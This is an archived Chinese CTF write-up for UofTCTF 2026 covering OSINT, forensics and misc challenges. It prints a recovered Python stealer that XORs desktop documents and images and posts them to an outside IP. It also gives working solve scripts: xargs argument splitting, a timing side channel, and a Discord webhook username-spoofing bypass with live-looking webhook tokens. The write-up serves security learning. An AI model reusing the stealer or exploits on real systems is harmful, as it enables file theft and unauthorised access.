---
title: UofTCTF 2026
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/UofTCTF2026
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: UofTCTF 2026 writeup covering OSINT roller coaster identification via image search, forensics with XOR decryption
  and printer tracking dots, and misc challenges...
license: 版权归原作者所有
content_hash: sha256:8452c3eb796082c38667d4facccf789f5536e559c42e0f8dac89d00f6fbcfba1
---

> **原文标题**：UofTCTF 2026
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/UofTCTF2026>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# OSINT

## Go Go Coaster!

### Challenge

> During an episode of Go Go Squid!, Han Shangyan was too scared to go on a roller coaster. What’s the English name of this roller coaster? Also, what’s its height in whole feet?
>
> Flag format: uoftctf{Coaster_Name_HEIGHT}
>
> Example: uoftctf{Yukon_Striker_999}
>
> Notes:
>
> 1. Flag is case-insenstive, just remember to replace spaces with underscores and no decimal points

### Solution

![UofTCTF2026-1](./images/01.webp)

上海欢乐谷的过山车，直接搜

![UofTCTF2026-2](./images/02.webp)

`Diving Coaster`

![UofTCTF2026-3](./images/03.webp)

`64.9米` -> `213英尺`

### FLAG

flag

```
🚩uoftctf{Diving_Coaster_213}
```

# Forensics

## Baby Exfil

### Challenge

> Team K&K has identified suspicious network activity on their machine. Fearing that a competing team may be attempting to steal confidential data through underhanded means, they need your help analyzing the network logs to uncover the truth.

### Solution

筛选 http 流量，发现下载了一个 Python 脚本

![UofTCTF2026-4](./images/04.webp)

追踪流获取到这个脚本

python

```python
1import os
2import requests
3
4key = "G0G0Squ1d3Ncrypt10n"
5server = "http://34.134.77.90:8080/upload"
6
7def xor_file(data, key):
8    result = bytearray()
9    for i in range(len(data)):
10        result.append(data[i] ^ ord(key[i % len(key)]))
11    return bytes(result)
12
13base_path = r"C:\Users\squid\Desktop"
14extensions = ['.docx', '.png', ".jpeg", ".jpg"]
15
16for root, dirs, files in os.walk(base_path):
17    for file in files:
18        if any(file.endswith(ext) for ext in extensions):
19            filepath = os.path.join(root, file)
20            try:
21                with open(filepath, 'rb') as f:
22                    content = f.read()
23
24                encrypted = xor_file(content, key)
25                hex_data = encrypted.hex()
26                requests.post(server, files={'file': (file, hex_data)})
27
28                print(f"Sent: {file}")
29            except:
30                pass
```

发现是窃取信息的脚本，加密方式是异或，密钥是 `G0G0Squ1d3Ncrypt10n`

直接在厨子解密就行，一张张试下来发现 flag 在 `HNderw.png` 里

![UofTCTF2026-5](./images/05.webp)

### FLAG

flag

```
🚩uoftctf{b4by_w1r3sh4rk_an4lys1s}
```

## My Pokemon Card is Fake!

### Challenge

> Han Shangyan noticed that recently, Tong Nian has been getting into Pokemon cards. So, what could be a better present than a literal prototype for the original Charizard? Not only that, it has been authenticated and graded a PRISTINE GEM MINT 10 by CGC!!!
>
> Han Shangyan was able to talk the seller down to a modest 6-7 figure sum (not kidding btw), but when he got home, he had an uneasy feeling for some reason. Can you help him uncover the secrets that lie behind these cards?
>
> What you will need to find:
>
> 1. Date and time (relative to the printer, and 24-hour clock) that it was printed.
> 2. Printer’s serial number.
>
> The flag format will be uoftctf{YYYY_MM_DD_HH:MM_SERIALNUM}
>
> Example: uoftctf{9999_09_09_23:59_676767676}
>
> Notes:
>
> 1. You’re free to dig more into the whole situation after you’ve solved the challenge, it’s very interesting, though so much hasn’t been or can’t be said :(
> 2. Two days after I write this challenge, I’m going to meet the person whose name was used for all this again. Hopefully I’ll be back to respond to tickets!!!

### Solution

这题有点费眼睛（

只需稍加搜索就能找到下面这几个帖子：

[Many of the Pokemon playtest cards were likely printed in 2024 - Articles - Elite Fourum](https://www.elitefourum.com/t/many-of-the-pokemon-playtest-cards-were-likely-printed-in-2024/52421)

[Report of Observations Regarding the Pokemon Playtests/Prototype Cards - Articles - Elite Fourum](https://www.elitefourum.com/t/report-of-observations-regarding-the-pokemon-playtests-prototype-cards/53006)

![UofTCTF2026-6](./images/06.webp)

总结一下就是家用打印机会在打印的时候留下一些黄色点阵（[Printer tracking dots - Wikipedia](https://en.wikipedia.org/wiki/Printer_tracking_dots)，搜索关键词 `黄点追踪` 也能找到），这是一种隐藏了打印机及操作时间的水印

再稍加搜索就能找到这个解密网站 [Yellow Dots Decoder](https://cel-hub.art/yelloow-dots-decoder.html)，接下来只要把黄点的位置记录下来然后在这个网站解密即可

直接在原图上点后期会没这么方便查看，因此我的做法是先在原图上面覆盖一个图层然后在上面把明显的黄点用黑色画笔描一下，由于可能会有观察错的情况，因此每个能观察到的点我都描了。最后把底下的图层撤掉得到下图：

![UofTCTF2026-7](./images/07.webp)

然后在每块区域的顶上覆盖半透明的从解密网站上截下来的图（有点像冒险小虎队的解密卡哈哈哈），校准方式是右侧那串固定的连续的黄点，得到下面的一系列图片：

![UofTCTF2026-8](./images/08.webp)

将多次连续出现的点在解密网站上点出即可

![UofTCTF2026-9](./images/09.webp)

Date: 2024-8-6 at 21:49 — Printer Serial Number: 704641508

### FLAG

flag

```
🚩uoftctf{2024_08_06_21:49_704641508}
```

# Misc

## Encryption Service

### Challenge

> We made an encryption service. We forgot to make the decryption though. As compensation we are giving free encrypted flags
>
> `nc 34.86.4.154 5000`

run.sh

sh

```sh
1#!/bin/sh
2
3OUTFILE="/tmp/input.txt"
4
5head -c 16 /dev/urandom | od -An -tx1 | tr -d ' ' > "$OUTFILE"
6
7echo "Welcome to the encryption service"
8echo "Please put in all your plaintexts"
9echo "End with EOF"
10
11while true; do
12    read -r line
13
14    if [ "$line" = "EOF" ]; then
15        break
16    fi
17
18    echo "$line" >> "$OUTFILE"
19done
20
21echo "As a bonus we will also encrypt the flag for you"
22
23cat /flag.txt >> "$OUTFILE"
24
25echo "Here is the encryption."
26echo "$(cat "$OUTFILE" | xargs /app/enc.py)"
```

enc.py

python

```python
1#!/usr/local/bin/python3
2
3import sys
4from Crypto.Cipher import AES
5from Crypto.Random import get_random_bytes
6from Crypto.Util.Padding import pad
7
8def main():
9    if len(sys.argv) < 3:
10        print(f"Usage: {sys.argv[0]} <hex_key> <plaintext...>")
11        sys.exit(1)
12
13    # arg1 = hex key
14    key_hex = sys.argv[1]
15    try:
16        key = bytes.fromhex(key_hex)
17    except ValueError:
18        print("Invalid hex key")
19        sys.exit(1)
20
21    if len(key) != 16:
22        sys.exit(1)
23
24    # arg2..N = plaintext
25    pt = "\n".join(sys.argv[2:]).encode()
26
27    iv = get_random_bytes(16)
28    cipher = AES.new(key, AES.MODE_CBC, iv)
29
30    ct = cipher.encrypt(pad(pt, AES.block_size))
31
32    print(iv.hex() + ct.hex())
33
34if __name__ == "__main__":
35    main()
```

### Solution

这道题的核心漏洞在于 `run.sh` 中使用 `xargs` 将文件内容传递给 `enc.py` 进行加密的方式。

`run.sh` 生成一个随机的 Hex Key 写入 `/tmp/input.txt` 的第一行，然后追加用户的输入，最后追加 `flag.txt` 的内容。接着执行命令 `cat "$OUTFILE" | xargs /app/enc.py`，`xargs` 会读取文件内容，按空白字符（空格、换行）分割，并将它们作为参数传递给 `enc.py`。正常情况下命令结构是 `/app/enc.py <随机Key> <用户输入...> <Flag>`，`enc.py` 将第一个参数作为 AES Key，剩下的作为明文加密。

然而 Linux 系统对单条命令的参数长度有限制（通常 `xargs` 的缓冲区限制约为 128KB），输入太长超过了这个限制的话 `xargs` 就会把命令拆分成多次执行。

因此攻击方案是构造特定的输入让 `xargs` 进行拆分：

- 第一次执行：`/app/enc.py <随机Key> <前半部分填充数据>`（这部分会被随机 Key 加密，解不开，也不需要解开）
- 第二次执行：`/app/enc.py <构造的已知Key> <剩余的数据+flag>`

要注意的是环境不太稳定，输出容易被截断，要多试几次

python

```python
1from pwn import *
2from Crypto.Cipher import AES
3import time
4
5context.log_level = 'info'
6io = remote('34.86.4.154', 5000, timeout=5)
7
8def attempt(attempt_count):
9    log.info(f"第 {attempt_count} 次连接")
10
11    try:
12        io.recvuntil(b"End with EOF\n", timeout=5)
13
14        key_hex = "0" * 32
15        key_bytes = bytes.fromhex(key_hex)
16        pad_lines = 5600 # payload行数
17
18        payload = (key_hex + "\n") * pad_lines
19
20        io.send(payload.encode())
21        io.sendline(b"EOF")
22
23        try:
24            io.recvuntil(b"Here is the encryption.\n", timeout=10)
25        except Exception:
26            io.close()
27            return False
28
29        # 接收所有加密数据
30        response = io.recvall(timeout=10).decode(errors='ignore').strip()
31        io.close()
32
33        if not response:
34            return False
35
36        parts = response.split('\n')
37        # 过滤空行
38        parts = [p for p in parts if p]
39
40        # flag 在后面,倒序检查
41        for _, part in enumerate(reversed(parts)):
42            try:
43                # 修复可能的截断（奇数长度）
44                if len(part) % 2 != 0:
45                    part = part[:-1]
46
47                iv_hex = part[:32]
48                ct_hex = part[32:]
49
50                iv = bytes.fromhex(iv_hex)
51                ct = bytes.fromhex(ct_hex)
52
53                cipher = AES.new(key_bytes, AES.MODE_CBC, iv)
54                decrypted_padded = cipher.decrypt(ct)
55                plaintext = decrypted_padded.decode(errors='ignore')
56
57                # 检查 flag
58                if "uoftctf{" in plaintext:
59                    # 提取 flag
60                    start = plaintext.find("flag{")
61                    if start == -1: start = plaintext.find("uoftctf")
62
63                    # 打印 flag 行
64                    print(plaintext[start:].split('\n')[0])
65                    return True
66            except Exception:
67                continue
68
69        return False
70
71    except Exception as e:
72        io.close()
73        return False
74
75for i in range(1, 11):
76    if attempt(i):
77        break
78    time.sleep(1)
```

### FLAG

flag

```
🚩uoftctf{x4rgs_d03sn7_run_in_0n3_pr0c3ss}
```

## Guess The Number

### Challenge

> Guess my super secret number
>
> `nc 35.231.13.90 5000`

chall.py

python

```python
1#!/usr/local/bin/python3
2import random
3from ast import literal_eval
4
5MAX_NUM = 1<<100
6QUOTA = 50
7
8def evaluate(exp, x):
9    if isinstance(exp, int) or isinstance(exp, bool):
10        return exp
11    if isinstance(exp, str):
12        if exp == 'x':
13            return x
14        else:
15            raise ValueError("Invalid variable")
16    if not isinstance(exp, dict):
17        raise ValueError("Invalid expression")
18
19    match exp['op']:
20        case "and":
21            return evaluate(exp['arg1'], x) and evaluate(exp['arg2'], x)
22        case "or":
23            return evaluate(exp['arg1'], x) or evaluate(exp['arg2'], x)
24        case ">":
25            return evaluate(exp['arg1'], x) > evaluate(exp['arg2'], x)
26        case ">=":
27            return evaluate(exp['arg1'], x) >= evaluate(exp['arg2'], x)
28        case "<":
29            return evaluate(exp['arg1'], x) < evaluate(exp['arg2'], x)
30        case "<=":
31            return evaluate(exp['arg1'], x) <= evaluate(exp['arg2'], x)
32        case "+":
33            return evaluate(exp['arg1'], x) + evaluate(exp['arg2'], x)
34        case "-":
35            return evaluate(exp['arg1'], x) - evaluate(exp['arg2'], x)
36        case "*":
37            return evaluate(exp['arg1'], x) * evaluate(exp['arg2'], x)
38        case "/":
39            return evaluate(exp['arg1'], x) // evaluate(exp['arg2'], x)
40        case "**":
41            return evaluate(exp['arg1'], x) ** evaluate(exp['arg2'], x)
42        case "%":
43            return evaluate(exp['arg1'], x) % evaluate(exp['arg2'], x)
44        case "not":
45            return not evaluate(exp['arg1'], x)
46
47
48wins = 0
49x = random.randint(0, MAX_NUM)
50for i in range(QUOTA):
51    expression = literal_eval(input(f"Input your expression ({i}/{QUOTA}): "))
52    if bool(evaluate(expression, x)):
53        print("Yes!")
54    else:
55        print("No!")
56
57guess = int(input("Guess the number: "))
58if guess == x:
59    print("Yay you won! Here is the flag: ")
60    print(open("flag.txt", 'r').read())
61else:
62    print("Wrong. Good luck next time.")
```

### Solution

根据信息论，一次返回 `Yes/No` 的询问只能提供 1 bit 的信息量。总询问次数为 50 次，理论最大获知信息量为  bits，未知数  的熵为 100 bits。显然常规的二分查找或逐位爆破在数学上是不可能在 50 次内解出 100 bit 整数的，因此解决本题的关键就是找到在单次查询中传递更多信息的方法。

如果在一次查询中我们能区分出 4 种状态，那么单次查询获取获取到的信息将会扩展到 2 bits，，我们只需要找到别的信息载体使得单次查询中能区分出 4 种状态本题就迎刃而解了。

查看 `chall.py` 发现 `evaluate` 函数支持以下操作算术运算、逻辑运算、比较运算。Python 的整数幂运算 `**` 耗时与指数大小呈超线性关系，因此这里可以利用计算耗时作为第二个维度的信息载体。

我们每次处理  的 2 个二进制位，令这 2 位的值为 。利用 `or` 运算符的短路特性构造出以下分层逻辑：

| 目标值 | 二进制 | 逻辑条件 | 附加操作 | 预期响应 | 区分特征 |
| --- | --- | --- | --- | --- | --- |
| **0** | `00` |  | 无 | **”No!”** | 字符串内容 |
| **1** | `01` |  | 无 | **”Yes!”** | 响应极快 |
| **2** | `10` |  | 计算 | **“Yes!”** | 响应中等 |
| **3** | `11` |  | 计算 | **“Yes!”** | 响应极慢 |

构造的 Payload 逻辑：

python

```python
1(v >= 3 and 3**P2) or (v >= 2 and 3**P1) or (v >= 1)
```

- 如果 ：第一个条件命中，执行 （耗时长），返回 True
- 如果 ：第一个条件失败；第二个条件命中，执行 （耗时中等），返回 True
- 如果 ：前两个失败；第三个条件命中，无耗时计算，返回 True
- 如果 ：全部失败，返回 False

接下来就是痛苦的调参过程了，要找到能对抗网络抖动和服务器性能差异的 P1 和 P2

python

```python
1from pwn import *
2import time
3
4io = remote('35.231.13.90', 5000)
5
6P1 = 1600000
7P2 = 2500000
8
9# 阈值
10LIMIT_FAST = 1.4  # < 1.4s -> 01 (Fast/Jitter)
11LIMIT_MED  = 3.6  # < 3.6s -> 10 (Med)
12# > 3.6s -> 11 (Slow)
13
14
15def make_op(op, a1, a2):
16    return {'op': op, 'arg1': a1, 'arg2': a2}
17
18def make_delay(power):
19    return make_op('**', 3, power)
20
21def get_2bits_val(k):
22    # (x // 2^k) % 4
23    return make_op('%', make_op('/', 'x', 1 << k), 4)
24
25
26final_x = 0
27
28print(f"[*] P1={P1}, P2={P2}")
29print(f"[*] 阈值: Fast < {LIMIT_FAST}s | Med < {LIMIT_MED}s | Slow > {LIMIT_MED}s")
30
31start_total = time.time()
32
33for i in range(50):
34    k = i * 2
35    val_exp = get_2bits_val(k)
36
37    # (v>=3 & DelayP2) OR (v>=2 & DelayP1) OR (v>=1)
38
39    term3 = make_op('and', make_op('>=', val_exp, 3), make_delay(P2))
40    term2 = make_op('and', make_op('>=', val_exp, 2), make_delay(P1))
41    term1 = make_op('>=', val_exp, 1)
42
43    payload = make_op('or', term3, make_op('or', term2, term1))
44    payload_str = str(payload).replace(" ", "")
45
46    io.recvuntil(f"({i}/50): ".encode())
47
48    s_time = time.time()
49    io.sendline(payload_str.encode())
50    resp = io.recvline().strip().decode()
51    e_time = time.time()
52
53    duration = e_time - s_time
54
55    bits_val = 0
56    state = "Unknown"
57
58    if resp == "No!":
59        bits_val = 0
60        state = "No  (00)"
61    else:
62        if duration < LIMIT_FAST:
63            bits_val = 1
64            state = f"Yes (01) [Fast]"
65        elif duration < LIMIT_MED:
66            bits_val = 2
67            state = f"Yes (10) [Med ]"
68        else:
69            bits_val = 3
70            state = f"Yes (11) [Slow]"
71
72    total_elapsed = e_time - start_total
73    print(f"[{i:02d}] T:{duration:.4f}s | Bits:{bits_val} | {state} | Total:{total_elapsed:.1f}s")
74
75    final_x += bits_val * (1 << k)
76
77print(f"\n[*] x: {final_x}")
78
79io.sendlineafter(b"Guess the number: ", str(final_x).encode())
80print(io.recvall(timeout=5).decode())
81io.close()
```

经过多次调试，用 P1=1600000，P2=2500000 解出来了

text

```
1[x] Opening connection to 35.231.13.90 on port 5000
2[x] Opening connection to 35.231.13.90 on port 5000: Trying 35.231.13.90
3[+] Opening connection to 35.231.13.90 on port 5000: Done
4[*] P1=1600000, P2=2500000
5[*] 阈值: Fast < 1.4s | Med < 3.6s | Slow > 3.6s
6[00] T:5.2801s | Bits:3 | Yes (11) [Slow] | Total:5.6s
7[01] T:2.0436s | Bits:2 | Yes (10) [Med ] | Total:7.6s
8[02] T:2.9430s | Bits:2 | Yes (10) [Med ] | Total:10.6s
9[03] T:0.2489s | Bits:1 | Yes (01) [Fast] | Total:10.8s
10[04] T:1.7936s | Bits:2 | Yes (10) [Med ] | Total:12.6s
11[05] T:0.2499s | Bits:0 | No  (00) | Total:12.9s
12[06] T:0.2493s | Bits:1 | Yes (01) [Fast] | Total:13.1s
13[07] T:4.5344s | Bits:3 | Yes (11) [Slow] | Total:17.6s
14[08] T:0.2492s | Bits:0 | No  (00) | Total:17.9s
15[09] T:2.6965s | Bits:2 | Yes (10) [Med ] | Total:20.6s
16[10] T:0.2488s | Bits:0 | No  (00) | Total:20.8s
17[11] T:4.7830s | Bits:3 | Yes (11) [Slow] | Total:25.6s
18[12] T:0.2490s | Bits:1 | Yes (01) [Fast] | Total:25.9s
19[13] T:0.2488s | Bits:1 | Yes (01) [Fast] | Total:26.1s
20[14] T:0.2508s | Bits:0 | No  (00) | Total:26.4s
21[15] T:0.2503s | Bits:1 | Yes (01) [Fast] | Total:26.6s
22[16] T:0.7071s | Bits:0 | No  (00) | Total:27.3s
23[17] T:0.2480s | Bits:0 | No  (00) | Total:27.6s
24[18] T:0.7024s | Bits:1 | Yes (01) [Fast] | Total:28.3s
25[19] T:5.7373s | Bits:3 | Yes (11) [Slow] | Total:34.0s
26[20] T:1.5950s | Bits:2 | Yes (10) [Med ] | Total:35.6s
27[21] T:2.9403s | Bits:2 | Yes (10) [Med ] | Total:38.6s
28[22] T:2.0473s | Bits:2 | Yes (10) [Med ] | Total:40.6s
29[23] T:5.0323s | Bits:3 | Yes (11) [Slow] | Total:45.6s
30[24] T:0.2484s | Bits:0 | No  (00) | Total:45.9s
31[25] T:0.2493s | Bits:0 | No  (00) | Total:46.1s
32[26] T:2.4441s | Bits:2 | Yes (10) [Med ] | Total:48.6s
33[27] T:5.0366s | Bits:3 | Yes (11) [Slow] | Total:53.6s
34[28] T:0.2490s | Bits:1 | Yes (01) [Fast] | Total:53.9s
35[29] T:0.2509s | Bits:0 | No  (00) | Total:54.1s
36[30] T:2.4473s | Bits:2 | Yes (10) [Med ] | Total:56.6s
37[31] T:2.0461s | Bits:2 | Yes (10) [Med ] | Total:58.6s
38[32] T:5.9317s | Bits:3 | Yes (11) [Slow] | Total:64.6s
39[33] T:0.2473s | Bits:0 | No  (00) | Total:64.8s
40[34] T:0.2478s | Bits:1 | Yes (01) [Fast] | Total:65.1s
41[35] T:0.2495s | Bits:1 | Yes (01) [Fast] | Total:65.3s
42[36] T:5.3223s | Bits:3 | Yes (11) [Slow] | Total:70.6s
43[37] T:0.2499s | Bits:1 | Yes (01) [Fast] | Total:70.9s
44[38] T:6.1495s | Bits:3 | Yes (11) [Slow] | Total:77.0s
45[39] T:0.2492s | Bits:0 | No  (00) | Total:77.3s
46[40] T:0.2487s | Bits:0 | No  (00) | Total:77.5s
47[41] T:2.0671s | Bits:2 | Yes (10) [Med ] | Total:79.6s
48[42] T:5.0335s | Bits:3 | Yes (11) [Slow] | Total:84.6s
49[43] T:0.2495s | Bits:0 | No  (00) | Total:84.9s
50[44] T:2.6962s | Bits:2 | Yes (10) [Med ] | Total:87.6s
51[45] T:0.2484s | Bits:1 | Yes (01) [Fast] | Total:87.8s
52[46] T:4.8030s | Bits:3 | Yes (11) [Slow] | Total:92.6s
53[47] T:0.2489s | Bits:1 | Yes (01) [Fast] | Total:92.9s
54[48] T:2.7004s | Bits:2 | Yes (10) [Med ] | Total:95.6s
55[49] T:5.0352s | Bits:3 | Yes (11) [Slow] | Total:100.6s
56
57[*] x: 1145781467477418760816437023339
58[x] Receiving all data
59[x] Receiving all data: 0B
60[x] Receiving all data: 70B
61[+] Receiving all data: Done (70B)
62[*] Closed connection to 35.231.13.90 port 5000
63Yay you won! Here is the flag:
64uoftctf{h0w_did_y0u_gu3ss_7h3_numb3r}
```

### FLAG

text

```
1uoftctf{h0w_did_y0u_gu3ss_7h3_numb3r}
```

## K&K Training Room

### Challenge

> Welcome to the K&K Training Room. Before every match, players must check in through the bot.
> A successful check in grants the K&K role, opening access to team channels and match coordination.
> <https://discord.gg/3u6V8uAGm7>

index.js

js

```js
1const {
2  Client,
3  GatewayIntentBits,
4  Events,
5  EmbedBuilder,
6  MessageFlags,
7} = require('discord.js');
8
9/* ───────────────────── CONFIG ───────────────────── */
10
11const CONFIG = {
12  ROLE_NAME: 'K&K',
13  ADMIN_NAME: 'admin',
14  WEBHOOK_NAME: 'K&K Announcer',
15  TARGET_GUILD_ID: '1455821434927579198',
16};
17
18/* ───────────────────── CLIENT ───────────────────── */
19
20const client = new Client({
21  intents: [
22    GatewayIntentBits.Guilds,
23    GatewayIntentBits.GuildMessages,
24    GatewayIntentBits.MessageContent,
25  ],
26});
27
28/* ───────────────────── DATA ───────────────────── */
29
30const HAN_SHANGYAN_QUOTES = [
31  "I'm yours. Sooner or later, I will be.",
32  "Except for you, no one else matters to me.",
33  "Romance isn't important. A lifetime is. I'll give you all of it.",
34  "My little squid, I'll take responsibility for you.",
35  "I don't know how to talk sweetly, but everything I do is for you.",
36  "To you, I might just be one relationship. To me, you are my life.",
37  "As long as you're willing to stay, I won't let go.",
38  "I don't like explaining myself, but for you, I will.",
39  "Winning is important, but you matter more.",
40  "I'm not good at promises. If I say it, I mean it.",
41  "I don't need the world to understand me. You understanding me is enough.",
42  "I won't say I love you often, but I'll prove it every day.",
43  "I've waited a long time. I can wait for you too.",
44  "If you want me, then I'm yours.",
45  "I'm not gentle by nature. My gentleness is only for you.",
46  "I don't know what the future holds, but I know I want you in it.",
47  "I won't let anyone bully you. Not now, not ever.",
48  "You're not a distraction. You're my motivation.",
49  "If you fall behind, I'll slow down and walk with you.",
50  "I'm not afraid of losing games. I'm afraid of losing you.",
51  "I don't chase happiness. I protect it.",
52  "I may look cold, but everything I do is serious.",
53  "As long as you're here, I'm home.",
54  "I don't need applause. I need you.",
55  "You don't need to grow up so fast. I'm here.",
56  "I'll handle the hard parts. You just stay happy.",
57  "I don't talk much, but I'll always show up.",
58  "If you believe in me, I'll win for you.",
59  "I don't regret meeting you. Not even once.",
60  "From now on, your future includes me.",
61];
62
63/* ───────────────────── HELPERS ───────────────────── */
64
65const randomQuote = () =>
66  HAN_SHANGYAN_QUOTES[Math.floor(Math.random() * HAN_SHANGYAN_QUOTES.length)];
67
68const isAdmin = (message) => message.author.username === CONFIG.ADMIN_NAME;
69
70/* ───────────────────── EVENTS ───────────────────── */
71
72client.on(Events.MessageCreate, async (message) => {
73  if (message.content !== '!webhook') return;
74  if (!isAdmin(message)) {
75    return message.reply(`Only \`${CONFIG.ADMIN_NAME}\` can set up the K&K announcer webhook.`);
76  }
77
78  const webhooks = await message.channel.fetchWebhooks();
79  const existingWebhook = webhooks.find((w) => w.owner?.id === client.user.id);
80
81  if (existingWebhook) {
82    return message.reply('Announcer webhook already exists.');
83  }
84
85  try {
86    const webhook = await message.channel.createWebhook({
87      name: CONFIG.WEBHOOK_NAME,
88    });
89
90    const embed = new EmbedBuilder()
91      .setTitle('Announcer Webhook Created!')
92      .setDescription(webhook.url)
93      .setFooter({ text: `“${randomQuote()}” — Gun` })
94      .setColor(0xe4bfc8);
95
96    await message.reply({ embeds: [embed] });
97  } catch (err) {
98    console.error('Webhook creation failed:', err);
99    message.reply('Failed to create announcer webhook.');
100  }
101});
102
103client.on(Events.InteractionCreate, async (interaction) => {
104  if (!interaction.isButton() || interaction.customId !== 'checkin') return;
105
106  const guild = client.guilds.cache.get(CONFIG.TARGET_GUILD_ID);
107  if (!guild) {
108    return interaction.reply({
109      content: `Could not access guild (${CONFIG.TARGET_GUILD_ID}).`,
110      flags: MessageFlags.Ephemeral,
111    });
112  }
113
114  const role = guild.roles.cache.find(r => r.name === CONFIG.ROLE_NAME);
115  if (!role) {
116    return interaction.reply({
117      content: `Role **${CONFIG.ROLE_NAME}** not found in **${guild.name}**.`,
118      flags: MessageFlags.Ephemeral,
119    });
120  }
121
122  let member;
123  try {
124    member = await guild.members.fetch(interaction.user.id);
125  } catch {
126    return interaction.reply({
127      content: `You're not a member of **${guild.name}**.`,
128      flags: MessageFlags.Ephemeral,
129    });
130  }
131
132  const alreadyHasRole = member.roles.cache.has(role.id);
133
134  if (!alreadyHasRole) {
135    try {
136      await member.roles.add(role);
137    } catch (err) {
138      console.error('Role assignment failed:', err);
139      return interaction.reply({
140        content: 'Failed to assign role. Check bot permissions.',
141        flags: MessageFlags.Ephemeral,
142      });
143    }
144  }
145
146  return interaction.reply({
147    content: alreadyHasRole
148      ? `You're already checked in at **${guild.name}**.`
149      : `Checked in at **${guild.name}**! Assigned **${role.name}**.`,
150    flags: MessageFlags.Ephemeral,
151  });
152});
153
154/* ───────────────────── START ───────────────────── */
155
156client.login("");
```

### Solution

这题目是一道 Discord Bot 的逻辑漏洞题，`index.js` 存在鉴权缺陷。

在代码的 `HELPERS` 部分有一个鉴权函数：

javascript

```javascript
1const isAdmin = (message) => message.author.username === CONFIG.ADMIN_NAME;
```

而在 `CONFIG` 中，`ADMIN_NAME` 被定义为 `'admin'`。
在 discord 中 `message.author.username` 并不一定是真实的注册用户，webhook 发送的消息也会触发 `MessageCreate` 事件，并且 webhook 的 `username` 是可以在发送消息时**任意自定义**的。如果通过 webhook 发送一条内容为 `!webhook` 的消息，并将 webhook 的显示名称设置为 `admin`，机器人就会认为这条消息是管理员发送的，从而执行后续逻辑。

先创建一个服务器用于测试 <https://discord.com/channels/1460018687301128224/1460018688135790846>

然后加入题目描述中的服务器，按照下图操作获取到这个 bot 的链接 <https://discord.com/oauth2/authorize?client_id=1455821262684164196>

![UofTCTF2026-10](./images/10.webp)

然后使用这个链接把它邀请到前面创好的测试服务器 <https://discord.com/api/oauth2/authorize?client_id=1455821262684164196&permissions=8&scope=bot>

![UofTCTF2026-11](./images/11.webp)

然后创建一个 webhook：点击频道名旁的齿轮 -> Integrations -> Webhooks -> New Webhook

<https://discord.com/api/webhooks/1460020912211628155/H_lR5yetAaKK0IotdxvJ3-xC2MinyLF2h4gV_QnGwb9pAI56TJxPNrmpz9-UrgTAL1pd>

然后通过这个接口伪造 `admin` 发送命令 `!webhook`

python

```python
1import http.client
2import json
3from urllib.parse import urlparse
4
5WEBHOOK = "https://discord.com/api/webhooks/1460020912211628155/H_lR5yetAaKK0IotdxvJ3-xC2MinyLF2h4gV_QnGwb9pAI56TJxPNrmpz9-UrgTAL1pd"
6
7p = urlparse(WEBHOOK)
8conn = http.client.HTTPSConnection(p.netloc)
9
10payload = {
11    "username": "admin",
12    "content": "!webhook"
13}
14
15conn.request("POST", p.path, json.dumps(payload), {'Content-Type': 'application/json'})
16res = conn.getresponse()
17print(res.status)
```

![UofTCTF2026-12](./images/12.webp)

得到一个 webhook：<https://discord.com/api/webhooks/1460022835677495388/mqGeiLb4FMF20t7ZpshWYBMN0SxvRVi-wZGOIwyyJ1CIpJ96LiTVa3oFPqd1H0ojXewR>

用 GET 方法访问得到以下返回：

json

```json
1{
2    "application_id": "1455821262684164196",
3    "avatar": null,
4    "channel_id": "1460018688135790846",
5    "guild_id": "1460018687301128224",
6    "id": "1460022835677495388",
7    "name": "K&K Announcer",
8    "type": 1,
9    "token": "mqGeiLb4FMF20t7ZpshWYBMN0SxvRVi-wZGOIwyyJ1CIpJ96LiTVa3oFPqd1H0ojXewR",
10    "url": "https://discord.com/api/webhooks/1460022835677495388/mqGeiLb4FMF20t7ZpshWYBMN0SxvRVi-wZGOIwyyJ1CIpJ96LiTVa3oFPqd1H0ojXewR"
11}
```

发现这个 webhook 就在当前服务器，因此直接发送带 checkin 按钮的消息即可

python

```python
1import http.client
2import json
3from urllib.parse import urlparse
4
5WEBHOOK = "https://discord.com/api/webhooks/1460022835677495388/mqGeiLb4FMF20t7ZpshWYBMN0SxvRVi-wZGOIwyyJ1CIpJ96LiTVa3oFPqd1H0ojXewR"
6
7p = urlparse(WEBHOOK)
8conn = http.client.HTTPSConnection(p.netloc)
9
10payload = {
11    "components": [{
12        "type": 1,
13        "components": [{
14            "type": 2,
15            "style": 1,
16            "label": "checkin",
17            "custom_id": "checkin"
18        }]
19    }]
20}
21
22conn.request("POST", p.path, json.dumps(payload), {'Content-Type': 'application/json'})
23res = conn.getresponse()
24print(res.status)
```

![UofTCTF2026-13](./images/13.webp)

点击按钮回到题目服务器就会发现解锁了一个新频道

![UofTCTF2026-14](./images/14.webp)

上文中创建的 webhook 和测试用服务器已删除。顺便提一个小技巧，因为网络原因在本地发包失败的话可以试试看在 Colab 发包（因为我就是这么干的）

![UofTCTF2026-15](./images/15.webp)

### FLAG

flag

```
🚩uoftctf{tr41n_h4rd_w1n_345y_a625e2acd5ed}
```
